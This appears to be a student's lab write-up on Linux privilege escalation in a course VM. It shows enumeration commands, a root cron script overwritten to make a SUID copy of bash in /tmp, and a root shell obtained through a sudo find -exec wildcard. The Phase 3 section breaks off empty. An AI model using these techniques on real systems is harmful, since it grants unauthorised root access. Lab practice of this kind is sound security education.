PHASE 0: Preperations/Checks
<img width="1347" height="565" alt="image" src="https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9" />
This screenshot shows hostname, id, and sudo -l.


[LINK to the LinPEAS FULL OUTPUT](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt)

<img width="1185" height="872" alt="image" src="https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36" />
This screenshot shows find /-perm -4000 -type f 2>/dev/null

<img width="1281" height="885" alt="image" src="https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af" />
This screenshot shows 

find / -perm -4000 -type f 2>/dev/null
ls -ld /opt/lab/bin
ls -la /opt/lab/bin
ls -ld /opt/lab/scripts
ls -la /opt/lab/scripts
ls -ld /etc/update-motd.d
cat /etc/cron.d/lab-backup
cat /etc/cron.d/lab-rotate
cat /etc/cron.d/lab-agent
echo "$PATH"


<img width="1184" height="610" alt="image" src="https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527" />



cat /etc/profile.d/lab-path.sh
ls -l /opt/lab/bin/agent
ls -l /opt/lab/bin/python3
cat /opt/lab/bin/backup.sh
cat /opt/lab/scripts/rotate.sh
ls -la /opt/lab/tools

PHASE 1: Writeable directory and root cron

<img width="926" height="380" alt="image" src="https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9" />
cat /etc/cron.d/lab-backup
ls -ld /opt/lab/bin
cat /opt/lab/bin/backup.sh

REPLACE IT

cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V1] Backup cron payload executed"
EOF
chmod +x /opt/lab/bin/backup.sh
cat /opt/lab/bin/backup.sh


Before waiting 5 min:
<img width="1616" height="614" alt="image" src="https://github.com/user-attachments/assets/51d0f848-04c5-4884-8547-6ad661775a1e" />
echo '#!/bin/bash' > /opt/lab/bin/backup.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/bin/backup.sh



After 5+ minutes:
<img width="1632" height="765" alt="image" src=" inhttps://github.com/user-attachments/assets/5d8c988a-6874-4dce-8e2f-8abbd1fe2838" />
After running the commands, it shows uid=0(root) in the final line. 


PHASE 2: Sudo NOPASSWD wildcard (find)
<img width="1306" height="588" alt="image" src="https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b" />
This screenshot shows running sudo find /opt/lab/tools/ -exec /bin/bash -p \;
this brings to root where I ran hostname and id.

PHASE 3: World-writable cron script

Before waiting 5 min:
<img width="1616" height="417" alt="image" src="https://github.com/user-attachments/assets/e4bdb74c-b9d7-408f-b9ca-6a8c39929d49" />


After waiting 5 min:


